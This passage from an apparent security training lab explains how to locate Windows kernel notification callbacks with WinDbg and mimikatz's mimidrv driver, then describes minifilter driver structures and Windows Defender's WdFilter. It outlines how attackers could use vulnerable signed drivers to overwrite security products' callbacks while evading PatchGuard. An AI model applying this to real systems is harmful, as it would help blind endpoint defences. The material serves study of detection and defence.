            <a href="https://d3fend.mitre.org/technique/d3f:ProcessAnalysis/">Process Analysis (D3-PA)</a>, and 
            <a href="https://d3fend.mitre.org/technique/d3f:SystemCallFiltering/">System Call Filtering (D3-SCF)</a>.
        </p>
    </div>
</div>


# Abusing Drivers to Locate Notification Callbacks

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **mimikatz.exe**: `C:\Kernel-Telemetry-Test\Artifacts\mimikatz.exe`
- **mimidrv.sys**: `C:\Kernel-Telemetry-Test\Artifacts\mimidrv.sys`

---

Callbacks are a valuable source of telemetry and information gathering, and an attacker may seek to understand the detection logic to `establish a circumvention method` or `neutralize the callbacks` so that they don't dispatch any information to sensors. To do this, they will need access to the kernel. They could exploit a vulnerable signed driver providing write primitives in the kernel, such as `dbutil_2_3.sys` or `RTCore64.sys`.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Vulnerable drivers such as  <code>dbutil_2_3.sys</code>, along with many others, can no longer be exploited in a non-test environment because their certificates have been revoked by Microsoft. As a result, they are no longer signed by a trusted authority and cannot be legitimately loaded into the Windows kernel. Other vulnerable drivers may still be signed but blocked from loading due to their inclusion in the <a href="https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/design/microsoft-recommended-driver-block-rules">Vulnerable Driver Blocklist</a>.</p>
    </div>
</div>


Secondly, the driver must locate the callbacks. For example, to locate callback functions triggered by process creation or deletion, it can inspect the contents of `nt!PspCreateProcessNotifyRoutine`, an array referencing all callbacks registered by drivers seeking to be notified of this event.

```shell
0: kd> dq nt!PspCreateProcessNotifyRoutine

fffff802`5a4ec260  ffffc30f`dc4501bf ffffc30f`dc68178f
fffff802`5a4ec270  ffffc30f`dede496f ffffc30f`dede4eaf
fffff802`5a4ec280  ffffc30f`dca262bf ffffc30f`dca2ceef
fffff802`5a4ec290  ffffc30f`dca2d3cf ffffc30f`dca2d90f
fffff802`5a4ec2a0  ffffc30f`dd4565af ffffc30f`dccd8daf
fffff802`5a4ec2b0  00000000`00000000 00000000`00000000
fffff802`5a4ec2c0  00000000`00000000 00000000`00000000
fffff802`5a4ec2d0  00000000`00000000 00000000`00000000
```

Each entry in this array is of type <a href="https://doxygen.reactos.org/dc/d8d/struct__EX__CALLBACK__ROUTINE__BLOCK.html">EX_CALLBACK_ROUTINE_BLOCK</a>:

```cpp
typedef struct _EX_CALLBACK_ROUTINE_BLOCK
{
    _EX_RUNDOWN_REF RundownProtect;
    void* Function;
    void* Context;
} EX_CALLBACK_ROUTINE_BLOCK, *PEX_CALLBACK_ROUTINE_BLOCK;
```

What interests us in this structure is the `Function` member, which holds a pointer to the callback function. To access it, we need to skip the `RundownProtect` member, which is 8 bytes in size, as shown below:

```shell
0: kd> ?? sizeof(nt!_EX_RUNDOWN_REF)
unsigned int64 8
```

For each entry, clear the insignificant bits by zeroing out the last digit of the address, then skip the first 8 bytes. The following commands demonstrate how to identify the driver that registered the callback, along with the callback function’s name and address, for certain entries in the `nt!PspCreateProcessNotifyRoutine` array. In this case, the drivers `cng.sys`, `CI.sys`, `tcpip.sys`, and `ksecdd.sys` are notified whenever a new process is created, as they have registered a process notification callback function:
 
```shell
0: kd> dq nt!PspCreateProcessNotifyRoutine
fffff802`5a4ec260  ffffc30f`dc4501bf ffffc30f`dc68178f
fffff802`5a4ec270  ffffc30f`dede496f ffffc30f`dede4eaf
fffff802`5a4ec280  ffffc30f`dca262bf ffffc30f`dca2ceef
fffff802`5a4ec290  ffffc30f`dca2d3cf ffffc30f`dca2d90f
fffff802`5a4ec2a0  ffffc30f`dd4565af ffffc30f`dccd8daf
fffff802`5a4ec2b0  00000000`00000000 00000000`00000000
fffff802`5a4ec2c0  00000000`00000000 00000000`00000000
fffff802`5a4ec2d0  00000000`00000000 00000000`00000000

0: kd> u poi(((ffffc30f`dc68178f & 0xFFFFFFFFFFFFFFF0) + 8)) L1
cng!CngCreateProcessNotifyRoutine:
fffff802`5ee57070 4883ec28        sub     rsp,28h

0: kd> u poi(((ffffc30f`dca262bf  & 0xFFFFFFFFFFFFFFF0) + 8)) L1
tcpip!CreateProcessNotifyRoutineEx:
fffff802`5fd85a70 48895c2408      mov     qword ptr [rsp+8],rbx

0: kd> u poi(((ffffc30f`dede4eaf  & 0xFFFFFFFFFFFFFFF0) + 8)) L1
ksecdd!KsecCreateProcessNotifyRoutine:
fffff802`5ec9ba40 4d85c0          test    r8,r8
```

---

We can also use the signed `mimidrv.sys` driver to locate all kernel callback functions. This driver will be instrumented from `mimikatz.exe` via [IOCTLs](https://learn.microsoft.com/en-us/windows/win32/devio/device-input-and-output-control-ioctl-). `mimidrv` has to be in the same directory as `mimikatz.exe`.

On Mimikatz, commands preceded by `!` are dedicated to driver interaction. `!+` will load the signed driver into the kernel:

```shell
mimikatz # !+
[*] 'mimidrv' service not present
[+] 'mimidrv' service successfully registered
[+] 'mimidrv' service ACL to everyone
[+] 'mimidrv' service started
```

Once the driver is loaded, we can list the location of callback functions for `each type of notification`. The `!notifProcess` command, for example, will list callback functions and the drivers that registered them for events related to process creation or deletion. `!notifThread` will do the same for threads, `!notifImage` will list callback functions triggered when an image is loaded, and `!notifReg` will list those monitoring registry operations.

```shell
mimikatz # !notifProcess
[00] 0xFFFFF80259B2DFA0 [ntoskrnl.exe + 0x32dfa0]
[01] 0xFFFFF8025EE57070 [cng.sys + 0x7070]
[02] 0xFFFFF8025F809B70 [WdFilter.sys + 0x79b70]
[03] 0xFFFFF8025EC9BA40 [ksecdd.sys + 0x1ba40]
[04] 0xFFFFF8025FD85A70 [tcpip.sys + 0x5a70]
[05] 0xFFFFF8026031D930 [iorate.sys + 0xd930]
[06] 0xFFFFF8025EDE0710 [CI.dll + 0x80710]
[07] 0xFFFFF80262666890 [dxgkrnl.sys + 0x6890]
[08] 0xFFFFF80262400A60 [vm3dmp.sys + 0x10a60]
[09] 0xFFFFF802747D3CE0 [peauth.sys + 0x43ce0]

mimikatz # !notifThread
[00] 0xFFFFF8025F7C7A50 [WdFilter.sys + 0x37a50]
[01] 0xFFFFF8025F809F20 [WdFilter.sys + 0x79f20]
[02] 0xFFFFF80274741060 [mmcss.sys + 0x1060]

mimikatz # !notifImage
[00] 0xFFFFF8025F80B110 [WdFilter.sys + 0x7b110]
[01] 0xFFFFF802622A17C0 [ahcache.sys + 0x217c0]

mimikatz # !notifReg
[00] 0xFFFFF8025F7C0060 [WdFilter.sys + 0x30060]
[01] 0xFFFFF80260C755E0 [UCPD.sys + 0x55e0]
[02] 0xFFFFF80259DD4FB0 [ntoskrnl.exe + 0x5d4fb0]
```

We can see the callbacks registered by `WdFilter.sys`, a minifilter driver belonging to the `Microsoft Windows Defender` suite. 

We can also list callback functions for object-related events, a type of callback we've also seen previously, by listing the associated pre- and post-operation functions using the `!notifObject` command:

```shell
mimikatz # !notifObject

 * TmTm
        Open        - 0xFFFFF8025954C630 [tm.sys + 0xc630]
        Close       - 0xFFFFF8025955B0B0 [tm.sys + 0x1b0b0]
        Delete      - 0xFFFFF8025955B7D0 [tm.sys + 0x1b7d0]
        Security    - 0xFFFFF80259E17490 [ntoskrnl.exe + 0x617490]

 * Desktop
        * Callback [type 3] - Handle 0xFFFFDA8D192807E0 (@ 0xFFFFDA8D19280840)
                PreOperation  : 0xFFFFF8025F7C8280 [WdFilter.sys + 0x38280]
        Open        - 0xFFFFF80259EC34A0 [ntoskrnl.exe + 0x6c34a0]
        Close       - 0xFFFFF80259EC46A0 [ntoskrnl.exe + 0x6c46a0]
        Delete      - 0xFFFFF80259ED23C0 [ntoskrnl.exe + 0x6d23c0]
        Security    - 0xFFFFF80259E17490 [ntoskrnl.exe + 0x617490]
        OkayToClose - 0xFFFFF80259EC3BF0 [ntoskrnl.exe + 0x6c3bf0]

 * Process
        * Callback [type 3] - Handle 0xFFFFDA8D192807E0 (@ 0xFFFFDA8D19280800)
                PreOperation  : 0xFFFFF8025F7C8280 [WdFilter.sys + 0x38280]
        Open        - 0xFFFFF80259EF2540 [ntoskrnl.exe + 0x6f2540]
        Close       - 0xFFFFF80259EB96E0 [ntoskrnl.exe + 0x6b96e0]
        Delete      - 0xFFFFF80259DE8010 [ntoskrnl.exe + 0x5e8010]
        Security    - 0xFFFFF80259E17490 [ntoskrnl.exe + 0x617490]
		<SNIP>
```

Locating the callback functions is, therefore, a trivial task for a malicious program backed by a signed driver, which can then <a href="https://br-sn.github.io/Removing-Kernel-Callbacks-Using-Signed-Drivers/">exploit the write capabilities of a vulnerable signed driver</a>, to overwrite the data in the `nt!PspCreateProcessNotifyRoutine` array, thus rendering the callback functions of defensive drivers belonging to security products useless.

It is important to note that tables containing references to callbacks triggered by certain kernel events, such as `PspCreateProcessNotifyRoutine`, are protected by <a href="https://en.wikipedia.org/wiki/Kernel_Patch_Protection">PatchGuard (Kernel Patch Protection)</a>. `PatchGuard` ensures the integrity of critical kernel structures and code to detect unauthorized modifications. It performs these integrity checks at randomized intervals, making it difficult for attackers to predict or intercept its operations.
However, this does not prevent an attacker from exploiting a vulnerable driver to overwrite the callbacks registered by a security product in a very short window around the malicious action, before restoring the original address, in order to reduce the chances of being detected by `PatchGuard`.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">By design, <code>PatchGuard</code> is disabled when kernel debugging is enabled on the Windows machine.</p>
    </div>
</div>


# File System (NTFS/NPFS) Minifilter Drivers

Thorough monitoring of file system activity within an operating system is a crucial component of telemetry for any security product. This is accomplished through `specialized` file system monitoring drivers called [Minifilter Drivers](https://learn.microsoft.comx/en-us/windows-hardware/drivers/ifs/filter-manager-concepts), which are designed to observe and interact with the file system. It is important to understand user interactions with files in order to detect potentially malicious behavior. For instance, if there is a sudden and extensive modification of a large set of files where each file is altered, a modified copy is created, and the original is deleted, this could signal `ransomware activity`. In such cases, the driver could take preventive measures, such as denying access to files or intentionally crashing the system to `minimize damage`. The driver may also create a backup of each file being modified or encrypted, allowing for recovery if the presence of ransomware is confirmed.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            File system manipulation techniques are categorized by the MITRE ATT&CK framework under techniques such as 
            <a href="https://attack.mitre.org/techniques/T1083/">File and Directory Discovery (T1083)</a>, 
            <a href="https://attack.mitre.org/techniques/T1565/">Data Manipulation (T1565)</a>, and 
            <a href="https://attack.mitre.org/techniques/T1564/005/">Hidden File System (T1564.005)</a>.
        </p>
    </div>
</div>


<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Monitoring file system integrity aligns with MITRE D3FEND techniques such as 
            <a href="https://d3fend.mitre.org/technique/d3f:FileIntegrityMonitoring/">File Integrity Monitoring (D3-FIM)</a> and 
            <a href="https://d3fend.mitre.org/technique/d3f:SystemFileAnalysis/">System File Analysis (D3-SFA)</a>.
        </p>
    </div>
</div>

A minifilter driver not only has the capability to monitor acitivy within [NTFS (NT File System)](https://en.wikipedia.org/wiki/NTFS), the default Windows file system, but can also observe operations on `named pipes`. Specifically, it can handle interactions with the `Named Pipe File System (NPFS)`, which is implemented by the `npfs.sys` driver. This activity can be particularly useful for detecting malicious behavior associated with pipes, such as privilege escalation attempts, data exfiltration and IPC-based communication between beacons.

---
## Filters Functions & Structures

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **QuerySec.exe**: `C:\Kernel-Telemetry-Test\Artifacts\QuerySec.exe`

---

Let's first examine the basic structures and functions of a minifilter driver, which we will rely on later.

The purpose of a defensive filesystem driver is to register one or more callbacks for each operation on a file or named pipe. Multiple callbacks can be associated with a single filter. The [FltRegisterFilter](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fltkernel/nf-fltkernel-fltregisterfilter) function is used to register a filter. It takes as parameters a pointer to the kernel object of the driver, a pointer to a [FLT_REGISTRATION](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fltkernel/ns-fltkernel-_flt_registration) structure containing all the information related to the filter registration, and it returns a pointer of type `PFLT_FILTER` to the registered filter.

```c
NTSTATUS FLTAPI FltRegisterFilter(
  [in]  PDRIVER_OBJECT         Driver,
  [in]  const FLT_REGISTRATION *Registration,
  [out] PFLT_FILTER            *RetFilter
);
```

The `FLT_REGISTRATION` structure includes, among other fields, pointers to various types of callbacks. The one we're primarily interested in is `OperationRegistration`, which is a pointer to an array of [FLT_OPERATION_REGISTRATION](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fltkernel/ns-fltkernel-_flt_operation_registration) structures. This array will contain all the callbacks we intend to register:

```c
typedef struct _FLT_REGISTRATION {
  USHORT                                      Size;
  USHORT                                      Version;
  FLT_REGISTRATION_FLAGS                      Flags;
  const FLT_CONTEXT_REGISTRATION              *ContextRegistration;
  const FLT_OPERATION_REGISTRATION            *OperationRegistration;
  PFLT_FILTER_UNLOAD_CALLBACK                 FilterUnloadCallback;
  PFLT_INSTANCE_SETUP_CALLBACK                InstanceSetupCallback;
  PFLT_INSTANCE_QUERY_TEARDOWN_CALLBACK       InstanceQueryTeardownCallback;
  PFLT_INSTANCE_TEARDOWN_CALLBACK             InstanceTeardownStartCallback;
  PFLT_INSTANCE_TEARDOWN_CALLBACK             InstanceTeardownCompleteCallback;
  PFLT_GENERATE_FILE_NAME                     GenerateFileNameCallback;
  PFLT_NORMALIZE_NAME_COMPONENT               NormalizeNameComponentCallback;
  PFLT_NORMALIZE_CONTEXT_CLEANUP              NormalizeContextCleanupCallback;
  PFLT_TRANSACTION_NOTIFICATION_CALLBACK      TransactionNotificationCallback;
  PFLT_NORMALIZE_NAME_COMPONENT_EX            NormalizeNameComponentExCallback;
  PFLT_SECTION_CONFLICT_NOTIFICATION_CALLBACK SectionNotificationCallback;
} FLT_REGISTRATION, *PFLT_REGISTRATION;
```

Each callback must reference the operation it monitors through the `MajorFunction` member, along with optional `Flags`, an optional `PreOperation` callback, which is triggered `before` the operation occurs, and a `PostOperation` callback that is invoked `after` the operation has been completed:

```c
typedef struct _FLT_OPERATION_REGISTRATION {
  UCHAR                            MajorFunction;
  FLT_OPERATION_REGISTRATION_FLAGS Flags;
  PFLT_PRE_OPERATION_CALLBACK      PreOperation;
  PFLT_POST_OPERATION_CALLBACK     PostOperation;
  PVOID                            Reserved1;
} FLT_OPERATION_REGISTRATION, *PFLT_OPERATION_REGISTRATION;
```

#### Major Functions and Their Purposes

There are various types of `MajorFunction` values corresponding to different file and named pipe operations. Below is a table listing all major functions along with the operations they represent:

| Major Function | Purpose |
| --- | --- |
| `IRP_MJ_CREATE (0x00)` | A new file is being created or a handle to an existing one is being opened. |
| `IRP_MJ_CREATE_NAMED_PIPE (0x01)` | A named pipe is being created or opened. |
| `IRP_MJ_CLOSE (0x02)` | A handle to a file object is being closed. |
| `IRP_MJ_READ (0x03)` | Data is being read from a file. |
| `IRP_MJ_WRITE (0x04)` | Data is being written to a file. |
| `IRP_MJ_QUERY_INFORMATION (0x05)` | Information about a file, such as its creation time, has been requested. |
| `IRP_MJ_SET_INFORMATION (0x06)` | Information about a file, such as its name, is being set or updated. |
| `IRP_MJ_QUERY_EA (0x07)` | A file’s extended information has been requested. |
| `IRP_MJ_SET_EA (0x08)` | A file’s extended information is being set or updated. |
| `IRP_MJ_LOCK_CONTROL (0x11)` | A lock is being placed on a file, such as via a call to `kernel32!LockFileEx()`. |
| `IRP_MJ_CREATE_MAILSLOT (0x13)` | A new mailslot is being created or opened. |
| `IRP_MJ_QUERY_SECURITY (0x14)` | Security information about a file is being requested. |
| `IRP_MJ_SET_SECURITY (0x15)` | Security information related to a file is being set or updated. |
| `IRP_MJ_SYSTEM_CONTROL (0x17)` | A new driver has been registered as a supplier of Windows Management Instrumentation. |

In reality, a minifilter driver intercepts operations based on IRPs ([I/O Request Packets](https://learn.microsoft.com/en-us/windows-hardware/drivers/gettingstarted/i-o-request-packets)), with each IRP being associated with a specific dispatch routine. For example, when the driver `ntfs.sys`, which implements the logic behind the NTFS, receives an `IRP_MJ_CREATE` request for a file, it dispatches it to its corresponding routine, i.e. `NtfsFsdCreate`, which handles the creation of the file within the file system. We can view all the IRPs handled by the `ntfs.sys` driver as well as the kernel addresses of the dispatch routines using the `!drvobj` command in WinDbg, as shown below:

```shell
0: kd> !drvobj \FileSystem\Ntfs 7

<SNIP>

Dispatch routines:
[00] IRP_MJ_CREATE                      fffff8042597bca0	Ntfs!NtfsFsdCreate
[01] IRP_MJ_CREATE_NAMED_PIPE           fffff8041ff159c0	nt!IopInvalidDeviceRequest
[02] IRP_MJ_CLOSE                       fffff8042597ae60	Ntfs!NtfsFsdClose
[03] IRP_MJ_READ                        fffff80425899070	Ntfs!NtfsFsdRead
[04] IRP_MJ_WRITE                       fffff804258aaf50	Ntfs!NtfsFsdWrite
[05] IRP_MJ_QUERY_INFORMATION           fffff8042597cd60	Ntfs!NtfsFsdDispatchWait
[06] IRP_MJ_SET_INFORMATION             fffff804259b0570	Ntfs!NtfsFsdSetInformation
[07] IRP_MJ_QUERY_EA                    fffff8042597cd60	Ntfs!NtfsFsdDispatchWait
[08] IRP_MJ_SET_EA                      fffff8042597cd60	Ntfs!NtfsFsdDispatchWait
[09] IRP_MJ_FLUSH_BUFFERS               fffff804259e40d0	Ntfs!NtfsFsdFlushBuffers
[0a] IRP_MJ_QUERY_VOLUME_INFORMATION    fffff804259e1780	Ntfs!NtfsFsdDispatch
[0b] IRP_MJ_SET_VOLUME_INFORMATION      fffff804259e1780	Ntfs!NtfsFsdDispatch
[0c] IRP_MJ_DIRECTORY_CONTROL           fffff80425971a40	Ntfs!NtfsFsdDirectoryControl
[0d] IRP_MJ_FILE_SYSTEM_CONTROL         fffff8042599dd50	Ntfs!NtfsFsdFileSystemControl
[0e] IRP_MJ_DEVICE_CONTROL              fffff8042599dbd0	Ntfs!NtfsFsdDeviceControl
[0f] IRP_MJ_INTERNAL_DEVICE_CONTROL     fffff8041ff159c0	nt!IopInvalidDeviceRequest
[10] IRP_MJ_SHUTDOWN                    fffff80425adfc10	Ntfs!NtfsFsdShutdown
[11] IRP_MJ_LOCK_CONTROL                fffff804258da160	Ntfs!NtfsFsdLockControl
[12] IRP_MJ_CLEANUP                     fffff8042597b800	Ntfs!NtfsFsdCleanup
[13] IRP_MJ_CREATE_MAILSLOT             fffff8041ff159c0	nt!IopInvalidDeviceRequest
[14] IRP_MJ_QUERY_SECURITY              fffff804259e1780	Ntfs!NtfsFsdDispatch
[15] IRP_MJ_SET_SECURITY                fffff804259e1780	Ntfs!NtfsFsdDispatch
[16] IRP_MJ_POWER                       fffff8041ff159c0	nt!IopInvalidDeviceRequest
[17] IRP_MJ_SYSTEM_CONTROL              fffff8041ff159c0	nt!IopInvalidDeviceRequest
[18] IRP_MJ_DEVICE_CHANGE               fffff8041ff159c0	nt!IopInvalidDeviceRequest
[19] IRP_MJ_QUERY_QUOTA                 fffff8042597cd60	Ntfs!NtfsFsdDispatchWait
[1a] IRP_MJ_SET_QUOTA                   fffff8042597cd60	Ntfs!NtfsFsdDispatchWait
[1b] IRP_MJ_PNP                         fffff804259f28a0	Ntfs!NtfsFsdPnp
```

Similarly, the `npfs.sys` driver, which implements the file system for named pipes, handles the same set of IRPs as `ntfs.sys`. This can be confirmed using the `!drvobj` command in WinDbg. As a result, we can use the same major functions to monitor operations on both files and named pipes. For instance, `IRP_MJ_WRITE` allows us to intercept write operations not only to files `but also to named pipes`. We will simply need to specify in the filter driver that we intend to monitor NPFS as well.

```shell
0: kd> !drvobj \FileSystem\Npfs 7
Driver object (ffffd20f82f54d80) is for:
 \FileSystem\Npfs

<SNIP>

Dispatch routines:
[00] IRP_MJ_CREATE                      fffff8042701b540	Npfs!NpFsdCreate
[01] IRP_MJ_CREATE_NAMED_PIPE           fffff8042701b140	Npfs!NpFsdCreateNamedPipe
[02] IRP_MJ_CLOSE                       fffff8042701e610	Npfs!NpFsdClose
[03] IRP_MJ_READ                        fffff8042701d0a0	Npfs!NpFsdRead
[04] IRP_MJ_WRITE                       fffff8042701d7a0	Npfs!NpFsdWrite
[05] IRP_MJ_QUERY_INFORMATION           fffff8042701f6a0	Npfs!NpFsdQueryInformation
[06] IRP_MJ_SET_INFORMATION             fffff8042701f4c0	Npfs!NpFsdSetInformation
[07] IRP_MJ_QUERY_EA                    fffff8041ff159c0	nt!IopInvalidDeviceRequest
[08] IRP_MJ_SET_EA                      fffff8041ff159c0	nt!IopInvalidDeviceRequest
[09] IRP_MJ_FLUSH_BUFFERS               fffff8042701a4b0	Npfs!NpFsdFlushBuffers
[0a] IRP_MJ_QUERY_VOLUME_INFORMATION    fffff804270264f0	Npfs!NpFsdQueryVolumeInformation
[0b] IRP_MJ_SET_VOLUME_INFORMATION      fffff8041ff159c0	nt!IopInvalidDeviceRequest
[0c] IRP_MJ_DIRECTORY_CONTROL           fffff80427022f90	Npfs!NpFsdDirectoryControl
[0d] IRP_MJ_FILE_SYSTEM_CONTROL         fffff8042701c820	Npfs!NpFsdFileSystemControl
[0e] IRP_MJ_DEVICE_CONTROL              fffff8041ff159c0	nt!IopInvalidDeviceRequest
[0f] IRP_MJ_INTERNAL_DEVICE_CONTROL     fffff8041ff159c0	nt!IopInvalidDeviceRequest
[10] IRP_MJ_SHUTDOWN                    fffff8041ff159c0	nt!IopInvalidDeviceRequest
[11] IRP_MJ_LOCK_CONTROL                fffff8041ff159c0	nt!IopInvalidDeviceRequest
[12] IRP_MJ_CLEANUP                     fffff8042701e870	Npfs!NpFsdCleanup
[13] IRP_MJ_CREATE_MAILSLOT             fffff8041ff159c0	nt!IopInvalidDeviceRequest
[14] IRP_MJ_QUERY_SECURITY              fffff804270200d0	Npfs!NpFsdQuerySecurityInfo
[15] IRP_MJ_SET_SECURITY                fffff8042701f820	Npfs!NpFsdSetSecurityInfo
[16] IRP_MJ_POWER                       fffff8041ff159c0	nt!IopInvalidDeviceRequest
[17] IRP_MJ_SYSTEM_CONTROL              fffff8041ff159c0	nt!IopInvalidDeviceRequest
[18] IRP_MJ_DEVICE_CHANGE               fffff8041ff159c0	nt!IopInvalidDeviceRequest
[19] IRP_MJ_QUERY_QUOTA                 fffff8041ff159c0	nt!IopInvalidDeviceRequest
[1a] IRP_MJ_SET_QUOTA                   fffff8041ff159c0	nt!IopInvalidDeviceRequest
[1b] IRP_MJ_PNP                         fffff8041ff159c0	nt!IopInvalidDeviceRequest

```

The pre-operation and post-operation callbacks have the following respective prototypes:

```c
PFLT_PRE_OPERATION_CALLBACK PfltPreOperationCallback;  // Triggered before the operation happens

FLT_PREOP_CALLBACK_STATUS PfltPreOperationCallback(
  [in, out] PFLT_CALLBACK_DATA Data,
  [in]      PCFLT_RELATED_OBJECTS FltObjects,
  [out]     PVOID *CompletionContext
)

PFLT_POST_OPERATION_CALLBACK PfltPostOperationCallback; // Triggered after the operation happens

FLT_POSTOP_CALLBACK_STATUS PfltPostOperationCallback(
  [in, out]      PFLT_CALLBACK_DATA Data,
  [in]           PCFLT_RELATED_OBJECTS FltObjects,
  [in, optional] PVOID CompletionContext,
  [in]           FLT_POST_OPERATION_FLAGS Flags
)
```

The `Data` argument, of type [`FLT_CALLBACK_DATA`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/fltkernel/ns-fltkernel-_flt_callback_data), represents an I/O operation intercepted by a minifilter driver. It includes fields such as `Thread`, which provides the kernel object (`ETHREAD`) address of the thread that initiated the operation, and `IoPb`, which contains information about the I/O operation. `RequestorMode` indicates whether the operation was initiated by a user-mode or kernel-mode component:

```c
typedef struct _FLT_CALLBACK_DATA {
  FLT_CALLBACK_DATA_FLAGS     Flags;
  PETHREAD                    Thread;
  PFLT_IO_PARAMETER_BLOCK     Iopb;
  IO_STATUS_BLOCK             IoStatus;
  struct _FLT_TAG_DATA_BUFFER *TagData;
  union {
    struct {
      LIST_ENTRY QueueLinks;
      PVOID      QueueContext[2];
    };
    PVOID FilterContext[4];
  };
  KPROCESSOR_MODE             RequestorMode;
} FLT_CALLBACK_DATA, *PFLT_CALLBACK_DATA;
```

The `FltObjects` member, which is of type `PCFLT_RELATED_OBJECTS`, contains pointers to various objects related to the operation. For instance, the `FileObject` will describe the `file` or `named pipe` involved in the operation.

```cpp
typedef struct _FLT_RELATED_OBJECTS {
  USHORT        Size;
  USHORT        TransactionContext;
  PFLT_FILTER   Filter;
  PFLT_VOLUME   Volume;
  PFLT_INSTANCE Instance;
  PFILE_OBJECT  FileObject;
  PKTRANSACTION Transaction;
} FLT_RELATED_OBJECTS, *PFLT_RELATED_OBJECTS;
```

#### Exploring WdFilter.sys, the Windows Defender Minifilter Driver

In WinDbg, the extension command `!fltkd.filters` will return all the filter instances registered on the system along with their altitudes. Each instance is of type [FLT_INSTANCE](https://fsfilters.blogspot.com/2010/02/filter-manager-concepts-part-4.html). We will see three instances belonging to `WdFilter.sys`, the minifilter driver of the Windows Defender suite.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The altitude of a filter describes its <code>priority</code> and <code>order</code>; the higher the altitude, the more priority it has in the order of callback invocation.
</p>
    </div>
</div>

```shell
0: kd> !fltkd.filters

Filter List: ffffac0671d4e180 "Frame 0" 
   FLT_FILTER: ffffac0674ac85f0 "bindflt" "409800"
   FLT_FILTER: ffffac0671e77a20 "WdFilter" "328010"
      FLT_INSTANCE: ffffac0671e678a0 "WdFilter Instance" "328010"
      FLT_INSTANCE: ffffac0671f02050 "WdFilter Instance" "328010"
      FLT_INSTANCE: ffffac067309b1e0 "WdFilter Instance" "328010"
   FLT_FILTER: ffffac0674c9ca60 "storqosflt" "244000"
   FLT_FILTER: ffffac0674ad6a20 "wcifs" "189900"
   FLT_FILTER: ffffac067389c010 "CldFlt" "180451"
   FLT_FILTER: ffffac0671ceb970 "FileCrypt" "141100"
   FLT_FILTER: ffffac0674c82010 "luafv" "135000"
      FLT_INSTANCE: ffffac0674c84010 "luafv" "135000"
   FLT_FILTER: ffffac0671fe0390 "npsvctrig" "46000"
      FLT_INSTANCE: ffffac0671f027e0 "npsvctrig" "46000"
   FLT_FILTER: ffffac0671e6d560 "Wof" "40700"
      FLT_INSTANCE: ffffac0671ce8b20 "Wof Instance" "40700"
      FLT_INSTANCE: ffffac0671fb6350 "Wof Instance" "40700"
   FLT_FILTER: ffffac0671e6d010 "FileInfo" "40500"
      FLT_INSTANCE: ffffac0671c378a0 "FileInfo" "40500"
      FLT_INSTANCE: ffffac0671cbba20 "FileInfo" "40500"
      FLT_INSTANCE: ffffac067305b950 "FileInfo" "40500"
```

Each `FLT_FILTER` entry represents a `loaded` minifilter driver, while each `FLT_INSTANCE` shows an attachment of that filter to a specific volume. For example, `WdFilter`, the Windows Defender minifilter, appears three times, meaning it is actively attached to three volumes on the system. Thus, each instance is a per-volume object that enables the filter to inspect and control I/O for that volume. This can be verified by listing all system volumes and the filter instances attached to them using the command `!fltkd.volumes`.

```shell
0: kd> !fltkd.volumes

Volume List: ffffac0671d4e200 "Frame 0" 
   FLT_VOLUME: ffffac0671c936d0 "\Device\Mup"
      FLT_INSTANCE: ffffac0671e678a0 "WdFilter Instance" "328010"
      FLT_INSTANCE: ffffac0671c378a0 "FileInfo" "40500"
   FLT_VOLUME: ffffac0671cae010 "\Device\HarddiskVolume2"
      FLT_INSTANCE: ffffac0671f02050 "WdFilter Instance" "328010"
      FLT_INSTANCE: ffffac0674c84010 "luafv" "135000"
      FLT_INSTANCE: ffffac0671ce8b20 "Wof Instance" "40700"
      FLT_INSTANCE: ffffac0671cbba20 "FileInfo" "40500"
   FLT_VOLUME: ffffac0671fb2010 "\Device\NamedPipe"
      FLT_INSTANCE: ffffac0671f027e0 "npsvctrig" "46000"
   FLT_VOLUME: ffffac0671fb3010 "\Device\Mailslot"
   FLT_VOLUME: ffffac06730565c0 "\Device\HarddiskVolume1"
      FLT_INSTANCE: ffffac067309b1e0 "WdFilter Instance" "328010"
      FLT_INSTANCE: ffffac0671fb6350 "Wof Instance" "40700"
      FLT_INSTANCE: ffffac067305b950 "FileInfo" "40500"
```

We can see the three instances of `WdFilter` attached to the following volumes:
`\Device\Mup`, `\Device\HarddiskVolume2`, and `\Device\HarddiskVolume1`.

Let's select the address of one of these filter instances and interpret it appropriately using the `dt` command. We see a member called `CallbackNodes`, which is an array.

```shell
0: kd> dt _FLT_INSTANCE ffffa70f0adb6010
FLTMGR!_FLT_INSTANCE
   +0x000 Base             : _FLT_OBJECT
   +0x030 OperationRundownRef : 0xffffa70f`0acee410 _EX_RUNDOWN_REF_CACHE_AWARE
   +0x038 Volume           : 0xffffa70f`0af31010 _FLT_VOLUME
   +0x040 Filter           : 0xffffa70f`0ac19730 _FLT_FILTER
   +0x048 Flags            : 20 ( INSFL_IN_STREAM_LIST_CTRL )
   +0x050 Altitude         : _UNICODE_STRING "328010"
   +0x060 Name             : _UNICODE_STRING "WdFilter Instance"
   +0x070 FilterLink       : _LIST_ENTRY [ 0xffffa70f`0af2e540 - 0xffffa70f`0ac9a910 ]
   +0x080 ContextLock      : _EX_PUSH_LOCK
   +0x088 Context          : 0xffffa70f`0af3bdb0 _CONTEXT_NODE
   +0x090 TransactionContexts : _CONTEXT_LIST_CTRL
